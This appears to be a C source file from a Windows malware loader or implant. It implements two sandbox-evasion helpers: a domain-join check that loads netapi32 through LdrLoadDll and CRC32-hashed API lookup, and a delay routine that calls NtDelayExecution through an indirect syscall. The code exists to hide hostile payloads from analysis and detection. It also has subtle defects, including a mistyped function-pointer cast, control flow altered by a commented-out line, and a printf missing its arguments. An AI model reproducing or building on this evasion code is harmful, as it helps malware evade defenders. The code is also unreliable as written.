#ifdef _DEBUG
#include <stdio.h>
#endif
#include "Include/Structs.h"
#include "Include/Helper.h"

BOOL IsDomainJoined() {

    // load netapi32 to our process dynamically
    WCHAR netapi[] = {'n','e','t','a','p','i','3','2',0};
    HANDLE hNetApi = NULL;
    if ((hNetApi = LdrLoadDll(netapi)) == NULL) {
#ifdef _DEBUG
        printf("[+] Failed to load netapi32\n");
#endif

        return -1;
    }

    // Update our global vars
    g_Modules.h_netapi32 = hNetApi;
    g_API.pNetGetJoinInformation = (fnNetGetJoinInformation)CustomGetProcA(g_Modules.h_netapi32, NetGetJoinInformation_CRC32);
    g_API.pNetApiBufferFree = (fnNetGetJoinInformation)CustomGetProcA(g_Modules.h_netapi32, NetApiBufferFree_CRC32);

    LPWSTR					szNameBuffer	= NULL;
    DWORD			NetStatus		= 0x00;
    NETSETUP_JOIN_STATUS	BufferType		= { 0 };

    fnNetGetJoinInformation pfnNetGetJoinInformation	= g_API.pNetGetJoinInformation;
    fnNetApiBufferFree pNetApiBufferFree                = g_API.pNetApiBufferFree;

    //getchar();
    if ((NetStatus = pfnNetGetJoinInformation(NULL, &szNameBuffer, &BufferType)) != 0x00)
        //printf("[!] NetGetJoinInformation Failed With Error: 0x%0.8X \n", NetStatus);

            if (szNameBuffer != NULL)
                pNetApiBufferFree(szNameBuffer);

    return ((NetStatus == 0x00) && (BufferType == NetSetupDomainName)) ? TRUE : FALSE;
}

VOID DelayExecution(IN FLOAT fMinutes, PNTAPI_FUNC g_Nt) {

    NTSTATUS			STATUS						= 0x00;
    DWORD				dwMilliSeconds				= fMinutes * 60000;					// Converting minutes to milliseconds
    LONGLONG            Delay						= dwMilliSeconds * 10000;			// Converting from milliseconds to the 100-nanosecond negative time interval
    LARGE_INTEGER       DelayInterval				= { .QuadPart = (-1 * Delay) };

    SET_SYSCALL(g_Nt->NtDelayExecution);
    if (!NT_SUCCESS(STATUS = RunSyscall(FALSE, &DelayInterval)) && STATUS != STATUS_TIMEOUT) {
#ifdef DEBUG
        printf("[!] NtDelayExecution Failed With Error: 0x%0.8X - %s.%d \n", STATUS);
#endif
    }
}